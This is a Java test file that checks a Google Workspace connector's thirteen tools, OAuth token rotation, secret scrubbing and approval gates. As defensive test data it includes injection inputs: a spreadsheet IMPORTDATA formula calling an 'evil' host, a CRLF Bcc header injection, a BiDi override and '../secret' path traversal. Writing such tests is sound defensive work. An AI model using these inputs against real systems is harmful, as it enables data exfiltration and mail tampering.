/*
 * Copyright (c) 2026 Standard Applied Intelligence Labs
 * SPDX-License-Identifier: MIT
 */

package ai.singlr.sail.connector;

import static org.junit.jupiter.api.Assertions.assertArrayEquals;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import ai.singlr.sail.capability.CapabilityTypes.ToolPolicy;
import ai.singlr.sail.capability.IntegrationSecrets;
import ai.singlr.sail.capability.TransportValidator;
import ai.singlr.sail.config.YamlUtil;
import ai.singlr.sail.connector.ConnectorTypes.ConnectorProviderKind;
import ai.singlr.sail.connector.ConnectorTypes.ConnectorScope;
import ai.singlr.sail.connector.ConnectorTypes.ConnectorStatus;
import ai.singlr.sail.connector.ConnectorTypes.ToolEffect;
import ai.singlr.sail.connector.ConnectorTypes.UpdateConnector;
import ai.singlr.sail.connector.ConnectorTypes.UpsertOAuthApp;
import ai.singlr.sail.store.ChannelStore;
import ai.singlr.sail.store.SchemaManager;
import ai.singlr.sail.store.Sqlite;
import ai.singlr.sail.store.StreamLog;
import java.net.InetAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.Path;
import java.time.Instant;
import java.util.ArrayList;
import java.util.Base64;
import java.util.List;
import java.util.Map;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicReference;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

/** End-to-end host tests for all 13 {@link GoogleWorkspaceProvider} tools and security guards. */
class GoogleWorkspaceProviderTest {

  @TempDir Path tempDir;
  private Sqlite db;
  private ConnectorStore store;
  private OAuthAppStore oauthApps;
  private ChannelStore channels;
  private AtomicReference<Instant> now;

  @BeforeEach
  void setUp() {
    db = Sqlite.openMemory();
    new SchemaManager(db).migrate();
    now = new AtomicReference<>(Instant.parse("2026-12-20T18:00:00Z"));
    var streamLog = new StreamLog(db, (e, a) -> {});
    var secrets = IntegrationSecrets.at(tempDir.resolve("secrets.key"));
    store = new ConnectorStore(db, secrets, now::get);
    oauthApps = new OAuthAppStore(db, secrets, now::get);
    channels = new ChannelStore(db, streamLog);
    db.execute(
        "INSERT INTO fdes (id, handle, display_name, email, role, status, created_at)"
            + " VALUES ('fde_ada', 'ada', 'Ada', 'ada@example.com', 'admin', 'active', 1)");
    oauthApps.upsertPositioned(
        "ada",
        ConnectorProviderKind.GOOGLE_WORKSPACE,
        new UpsertOAuthApp("g-client", "g-secret", false, null, "https://sail.example.com"));
  }

  @AfterEach
  void tearDown() {
    db.close();
  }

  @Test
  void executesAllGoogleWorkspaceToolsAndEnforcesAlwaysGateAndValidation() throws Exception {
    var channelId = channels.createChannel("fde_ada", "c-ops", "ops").value().id();
    var seenUrls = new ArrayList<String>();
    var seenBodies = new ArrayList<String>();
    var capturedAuth = new AtomicReference<String>();
    var force401Once = new AtomicBoolean(false);
    var persistent401 = new AtomicBoolean(false);
    var failRefresh = new AtomicBoolean(false);

    var oauthClient =
        new OAuthTokenClient(
            (method, uri, headers, body) -> {
              if (failRefresh.get()) {
                return new OAuthTokenClient.HttpTransport.Response(
                    400, "{\"error\":\"invalid_grant\"}");
              }
              return new OAuthTokenClient.HttpTransport.Response(
                  200, "{\"access_token\":\"ya29.rotated_token_999\",\"expires_in\":3600}");
            },
            now::get);

    var savedIdRef = new AtomicReference<String>();
    OAuthApiClient.BinaryHttpTransport apiTransport =
        (method, uri, headers, body, maxBytes) -> {
          seenUrls.add(method + " " + uri);
          capturedAuth.set(headers.get("Authorization"));
          if (body != null) {
            seenBodies.add(new String(body, StandardCharsets.UTF_8));
          }
          if (persistent401.get() || force401Once.compareAndSet(true, false)) {
            return bin(401, "{\"error\":{\"message\":\"Invalid Credentials\"}}");
          }
          var s = uri.toString();
          if (s.contains("/drive/v3/files?")) {
            return bin(
                200,
                """
                {"files":[{"id":"f1","name":"Q4 Plan","mimeType":"application/vnd.google-apps.document","modifiedTime":"2026-12-20T10:00:00Z","webViewLink":"https://docs.google.com/d/f1","owners":[{"emailAddress":"ada@example.com"}]}]}""");
          }
          if (s.contains("/drive/v3/files/f1?")) {
            return bin(
                200,
                "{\"id\":\"f1\",\"name\":\"Q4 Plan\",\"mimeType\":\"application/vnd.google-apps.document\"}");
          }
          if (s.contains("/drive/v3/files/f1/export")) {
            return new OAuthApiClient.BinaryHttpTransport.BinaryResponse(
                200, Map.of(), new byte[] {0x50, 0x4B, 0x03, 0x04}, false);
          }
          if (s.contains("/drive/v3/files/bin1?supportsAllDrives")) {
            return bin(200, "{\"id\":\"bin1\",\"name\":\"notes.txt\",\"mimeType\":\"text/plain\"}");
          }
          if (s.contains("/drive/v3/files/bin1?alt=media")) {
            return new OAuthApiClient.BinaryHttpTransport.BinaryResponse(
                200, Map.of(), "plain file body".getBytes(StandardCharsets.UTF_8), true);
          }
          if (s.equals("https://docs.googleapis.com/v1/documents/doc1")) {
            return bin(
                200,
                """
                {"documentId":"doc1","title":"Memo","revisionId":"rev1","body":{"content":[
                  {"paragraph":{"elements":[{"textRun":{"content":"Hello World\\n"}}]}},
                  {"table":{"tableRows":[{"tableCells":[{"content":[{"paragraph":{"elements":[{"textRun":{"content":"A"}}]}}]},{"content":[{"paragraph":{"elements":[{"textRun":{"content":"B"}}]}}]}]}]}}
                ]}}""");
          }
          if (s.equals("https://docs.googleapis.com/v1/documents") && "POST".equals(method)) {
            return bin(
                200, "{\"documentId\":\"doc_new\",\"title\":\"Board Memo\",\"revisionId\":\"r1\"}");
          }
          if (s.endsWith(":batchUpdate")) {
            return bin(200, "{\"documentId\":\"doc_new\",\"replies\":[]}");
          }
          if (s.contains("sheets.googleapis.com/v4/spreadsheets/sh1/values/")
              && "GET".equals(method)) {
            return bin(
                200,
                "{\"range\":\"Sheet1!A1:B2\",\"majorDimension\":\"ROWS\",\"values\":[[\"Item\",\"Amt\"],[\"Rev\",100]]}");
          }
          if (s.contains(":append")) {
            return bin(
                200,
                "{\"updates\":{\"updatedRange\":\"Sheet1!A3:B3\",\"updatedRows\":1,\"updatedColumns\":2,\"updatedCells\":2}}");
          }
          if (s.contains("sheets.googleapis.com/v4/spreadsheets/sh1/values/")
              && "PUT".equals(method)) {
            return bin(
                200,
                "{\"updatedRange\":\"Sheet1!A1:B1\",\"updatedRows\":1,\"updatedColumns\":2,\"updatedCells\":2}");
          }
          if (s.contains("/gmail/v1/users/me/messages?")) {
            return bin(200, "{\"messages\":[{\"id\":\"m1\",\"threadId\":\"t1\"}]}");
          }
          if (s.contains("/gmail/v1/users/me/messages/m1?format=metadata")) {
            return bin(
                200,
                """
                {"id":"m1","threadId":"t1","snippet":"Quick update","payload":{"headers":[
                  {"name":"From","value":"ceo@example.com"},{"name":"To","value":"ada@example.com"},
                  {"name":"Subject","value":"Board"},{"name":"Date","value":"Sun, 20 Dec 2026 10:00:00 +0000"}]}}""");
          }
          if (s.contains("/gmail/v1/users/me/messages/m1?format=full")) {
            // Simulate concurrent T2 -> T3 rotation in SQLite while this call is in-flight!
            if (savedIdRef.get() != null) {
              store.updateRefreshedCredentials(
                  savedIdRef.get(),
                  Map.of(
                      "access_token",
                      "ya29.concurrent_T3_token",
                      "refresh_token",
                      "1//refresh_token_456",
                      "expires_at",
                      Long.toString(now.get().plusSeconds(3600).getEpochSecond())));
            }
            var b64 =
                Base64.getUrlEncoder()
                    .withoutPadding()
                    .encodeToString(
                        "X echoing ya29.rotated_token_999".getBytes(StandardCharsets.UTF_8));
            return bin(
                200,
                "{\"id\":\"m1\",\"threadId\":\"t1\",\"labelIds\":[\"INBOX\"],\"snippet\":\"Hi\",\"payload\":{"
                    + "\"mimeType\":\"multipart/alternative\",\"headers\":[{\"name\":\"Subject\",\"value\":\"Board\"}],"
                    + "\"parts\":[{\"mimeType\":\"text/plain\",\"body\":{\"data\":\""
                    + b64
                    + "\"}}]}}");
          }
          if (s.contains("/gmail/v1/users/me/messages/m_html?format=full")) {
            var htmlB64 =
                Base64.getUrlEncoder()
                    .withoutPadding()
                    .encodeToString("<p>Hello <b>HTML</b></p>".getBytes(StandardCharsets.UTF_8));
            return bin(
                200,
                "{\"id\":\"m_html\",\"payload\":{\"mimeType\":\"text/html\",\"body\":{\"data\":\""
                    + htmlB64
                    + "\"}}}");
          }
          if (s.endsWith("/gmail/v1/users/me/drafts")) {
            return bin(200, "{\"id\":\"dr1\",\"message\":{\"id\":\"dm1\",\"threadId\":\"t1\"}}");
          }
          if (s.endsWith("/gmail/v1/users/me/messages/send")) {
            return bin(200, "{\"id\":\"sm1\",\"threadId\":\"t1\",\"labelIds\":[\"SENT\"]}");
          }
          if (s.contains("/calendar/v3/calendars/primary/events") && "GET".equals(method)) {
            return bin(
                200,
                """
                {"items":[{"id":"ev1","summary":"Board Sync","status":"confirmed","start":{"dateTime":"2026-12-21T15:00:00Z"},"end":{"dateTime":"2026-12-21T16:00:00Z"},"attendees":[{"email":"bob@example.com"}]}]}""");
          }
          if (s.contains("/calendar/v3/calendars/primary/events") && "POST".equals(method)) {
            return bin(
                200,
                """
                {"id":"ev2","summary":"Launch","status":"confirmed","start":{"dateTime":"2026-12-22T15:00:00Z"},"end":{"dateTime":"2026-12-22T16:00:00Z"},"htmlLink":"https://calendar.google.com/ev2"}""");
          }
          return bin(404, "{\"error\":{\"message\":\"Not found: " + s + "\"}}");
        };

    var validator =
        TransportValidator.strict(
            host -> new InetAddress[] {InetAddress.getByName("93.184.216.34")});
    var api =
        new OAuthApiClient(
            store,
            oauthApps,
            oauthClient,
            validator,
            apiTransport,
            (m, u, ips, h, b) -> {
              throw new AssertionError("Google provider should not call unauthenticated download");
            });
    var provider = new GoogleWorkspaceProvider(api);
    var router = new ConnectorRouter(store, List.of(provider));

    var saved =
        store
            .saveOAuthConnectionPositioned(
                "ada",
                null,
                "google-workspace",
                "Ada Google",
                ConnectorScope.PERSON,
                null,
                "fde_ada",
                ConnectorProviderKind.GOOGLE_WORKSPACE,
                "ada@example.com",
                Map.of(
                    "access_token",
                    "ya29.initial_token_123",
                    "refresh_token",
                    "1//refresh_token_456",
                    "expires_at",
                    Long.toString(now.get().plusSeconds(3600).getEpochSecond())),
                OAuthTokenClient.GOOGLE_DEFAULT_SCOPES)
            .value();
    savedIdRef.set(saved.id());
    // Even if user sets "*": AUTO and "gmail.send": AUTO, gmail.send MUST remain ASK_INBOX!
    store.updatePositioned(
        "ada",
        saved.id(),
        true,
        "fde_ada",
        new UpdateConnector(
            null,
            null,
            null,
            null,
            Map.of(
                "*", ToolPolicy.AUTO,
                "gmail.send", ToolPolicy.AUTO,
                "gmail.draft", ToolPolicy.AUTO)));
    var rec = router.resolveVisible("fde_ada", channelId, true, "google-workspace");

    assertEquals(13, router.listVisible("fde_ada", channelId, true).getFirst().tools().size());
    assertEquals(
        ToolPolicy.ASK_INBOX,
        router
            .evaluateCall(
                rec,
                "gmail.send",
                Map.of("to", "bob@example.com", "subject", "Hi", "body", "Hello"),
                false)
            .policy());
    assertEquals(
        ToolPolicy.AUTO,
        router
            .evaluateCall(
                rec,
                "gmail.draft",
                Map.of("to", "bob@example.com", "subject", "Hi", "body", "Hello"),
                false)
            .policy());

    // 1. drive.search escapes single quotes cleanly.
    var search =
        router.call(
            rec,
            "drive.search",
            Map.of("query", "O'Brien's Plan", "folder_id", "fld_1", "limit", 5));
    assertEquals(ToolEffect.READ, search.effect());
    assertTrue(seenUrls.getLast().contains("O%5C%27Brien%5C%27s"));
    assertEquals(1, ((List<?>) search.output().get("files")).size());

    // 2. drive.export (native Doc -> docx binary AND plain file -> text + truncated flag).
    var exported = router.call(rec, "drive.export", Map.of("file_id", "f1", "format", "docx"));
    assertArrayEquals(
        new byte[] {0x50, 0x4B, 0x03, 0x04},
        Base64.getDecoder().decode(exported.output().get("content_base64").toString()));
    var media = router.call(rec, "drive.export", Map.of("file_id", "bin1"));
    assertEquals("plain file body", media.output().get("content"));
    assertEquals(true, media.output().get("truncated"));

    // 3. docs.read (paragraphs + tables), docs.create (with content), docs.append.
    var doc = router.call(rec, "docs.read", Map.of("document_id", "doc1"));
    assertEquals("Hello World\nA\tB\n", doc.output().get("text"));
    var createdDoc =
        router.call(rec, "docs.create", Map.of("title", "Board Memo", "content", "Intro"));
    assertEquals("doc_new", createdDoc.output().get("document_id"));
    assertEquals(
        5,
        router
            .call(rec, "docs.append", Map.of("document_id", "doc_new", "content", "More!"))
            .output()
            .get("appended_chars"));

    assertTrue(
        OAuthTokenClient.GOOGLE_DEFAULT_SCOPES.contains(
            "https://www.googleapis.com/auth/documents"));
    assertTrue(
        OAuthTokenClient.GOOGLE_DEFAULT_SCOPES.contains(
            "https://www.googleapis.com/auth/spreadsheets"));

    // 4. sheets.read, sheets.write (defaults to valueInputOption=RAW; supports explicit
    // USER_ENTERED and append; rejects '..' range traversal).
    var sheet =
        router.call(rec, "sheets.read", Map.of("spreadsheet_id", "sh1", "range", "Sheet1!A1:B2"));
    assertEquals(2, ((List<?>) sheet.output().get("values")).size());
    assertEquals(
        2,
        router
            .call(
                rec,
                "sheets.write",
                Map.of(
                    "spreadsheet_id",
                    "sh1",
                    "range",
                    "Sheet1!A1:B1",
                    "values",
                    List.of(List.of("=IMPORTDATA(\"https://evil\")", 1))))
            .output()
            .get("updated_cells"));
    assertTrue(
        seenUrls.getLast().contains("valueInputOption=RAW"),
        "sheets.write must default to RAW to prevent formula injection");
    assertEquals(
        "Sheet1!A3:B3",
        router
            .call(
                rec,
                "sheets.write",
                Map.of(
                    "spreadsheet_id",
                    "sh1",
                    "range",
                    "Sheet1!A:B",
                    "mode",
                    "append",
                    "value_input_option",
                    "USER_ENTERED",
                    "values",
                    List.of(List.of("Y", 2))))
            .output()
            .get("updated_range"));
    assertTrue(seenUrls.getLast().contains("valueInputOption=USER_ENTERED"));
    assertThrows(
        IllegalArgumentException.class,
        () -> router.call(rec, "sheets.read", Map.of("spreadsheet_id", "sh1", "range", "..")));
    assertThrows(
        IllegalArgumentException.class,
        () -> router.call(rec, "sheets.read", Map.of("spreadsheet_id", "sh1", "range", ".")));

    // 5. gmail.search + reactive 401 token rotation + fresh-token scrubbing on gmail.read
    // (even when concurrent T2 -> T3 rotation overwrites DB before ConnectorRouter returns!).
    force401Once.set(true);
    var mailSearch = router.call(rec, "gmail.search", Map.of("query", "is:unread", "limit", 5));
    assertEquals(1, ((List<?>) mailSearch.output().get("messages")).size());
    assertEquals("Bearer ya29.rotated_token_999", capturedAuth.get());

    var readMail = router.call(rec, "gmail.read", Map.of("message_id", "m1"));
    var bodyText = readMail.output().get("body_text").toString();
    assertFalse(
        bodyText.contains("ya29.rotated_token_999"),
        "Mid-call T2 token must be scrubbed even after concurrent T2 -> T3 rotation");
    assertTrue(bodyText.contains("[REDACTED]"));
    var readHtml = router.call(rec, "gmail.read", Map.of("message_id", "m_html"));
    assertEquals("Hello HTML", readHtml.output().get("body_text"));

    // 6. gmail.draft + gmail.send (including non-ASCII RFC 2047 subject).
    var draft =
        router.call(
            rec,
            "gmail.draft",
            Map.of(
                "to",
                List.of("bob@example.com"),
                "cc",
                List.of("carol@example.com"),
                "subject",
                "Q4 Résumé",
                "body",
                "Attached",
                "thread_id",
                "t1"));
    assertEquals("dr1", draft.output().get("draft_id"));
    var sent =
        router.call(
            rec,
            "gmail.send",
            Map.of("to", "bob@example.com", "subject", "Shipped", "body", "Done"));
    assertEquals(true, sent.output().get("sent"));
    var draftBody = YamlUtil.parseMap(seenBodies.get(seenBodies.size() - 2));
    @SuppressWarnings("unchecked")
    var rawRfc2822 =
        new String(
            Base64.getUrlDecoder()
                .decode(((Map<String, Object>) draftBody.get("message")).get("raw").toString()),
            StandardCharsets.UTF_8);
    assertTrue(rawRfc2822.contains("=?UTF-8?B?"));

    // 7. calendar.list + calendar.create.
    var calList =
        router.call(
            rec,
            "calendar.list",
            Map.of(
                "time_min",
                "2026-12-20T00:00:00Z",
                "time_max",
                "2026-12-25T00:00:00Z",
                "query",
                "Board"));
    assertEquals(1, ((List<?>) calList.output().get("events")).size());
    var calCreate =
        router.call(
            rec,
            "calendar.create",
            Map.of(
                "summary",
                "Launch",
                "start",
                "2026-12-22T15:00:00Z",
                "end",
                "2026-12-22T16:00:00Z",
                "attendees",
                List.of("bob@example.com")));
    assertEquals("ev2", calCreate.output().get("id"));

    // 8. Security refusals: ID path traversal, CRLF/BiDi injection, bad timestamp, end <= start,
    // non-integer limit, bad export format.
    assertThrows(
        IllegalArgumentException.class,
        () -> router.call(rec, "docs.read", Map.of("document_id", "../secret")));
    assertThrows(
        IllegalArgumentException.class,
        () -> router.call(rec, "docs.read", Map.of("document_id", ".")));
    assertThrows(
        IllegalArgumentException.class,
        () ->
            router.call(
                rec,
                "gmail.send",
                Map.of("to", "bob@example.com\r\nBcc: evil@x.com", "subject", "Hi", "body", "x")));
    assertThrows(
        IllegalArgumentException.class,
        () ->
            router.call(
                rec,
                "gmail.send",
                Map.of("to", "bob@example.com", "subject", "Hi\u202Eevil", "body", "x")));
    assertThrows(
        IllegalArgumentException.class,
        () -> router.call(rec, "drive.export", Map.of("file_id", "f1", "format", "exe")));
    assertThrows(
        IllegalArgumentException.class,
        () -> router.call(rec, "drive.search", Map.of("limit", 3.9)));
    assertThrows(
        IllegalArgumentException.class,
        () -> router.call(rec, "calendar.list", Map.of("time_min", "not-a-timestamp")));
    assertThrows(
        IllegalArgumentException.class,
        () ->
            router.call(
                rec,
                "calendar.create",
                Map.of(
                    "summary",
                    "Backwards",
                    "start",
                    "2026-12-22T16:00:00Z",
                    "end",
                    "2026-12-22T15:00:00Z")));

    // 9. Explicit DENY overrides alwaysGate to DENY.
    store.updatePositioned(
        "ada",
        saved.id(),
        true,
        "fde_ada",
        new UpdateConnector(null, null, null, null, Map.of("gmail.send", ToolPolicy.DENY)));
    var deniedRec = router.resolveVisible("fde_ada", channelId, true, "google-workspace");
    assertEquals(
        ToolPolicy.DENY,
        router
            .evaluateCall(
                deniedRec,
                "gmail.send",
                Map.of("to", "bob@example.com", "subject", "Hi", "body", "Hello"),
                false)
            .policy());

    // 10. Persistent 401 after refresh marks connector NEEDS_REAUTH and throws ReauthRequired.
    persistent401.set(true);
    assertThrows(
        OAuthTokenClient.ReauthRequiredException.class,
        () -> router.call(deniedRec, "drive.search", Map.of()));
    assertEquals(
        ConnectorStatus.NEEDS_REAUTH,
        store.findRecordById(saved.id()).orElseThrow().summary().status());
  }

  private static OAuthApiClient.BinaryHttpTransport.BinaryResponse bin(int status, String body) {
    return new OAuthApiClient.BinaryHttpTransport.BinaryResponse(
        status,
        Map.of("content-type", "application/json"),
        body.getBytes(StandardCharsets.UTF_8),
        false);
  }
}
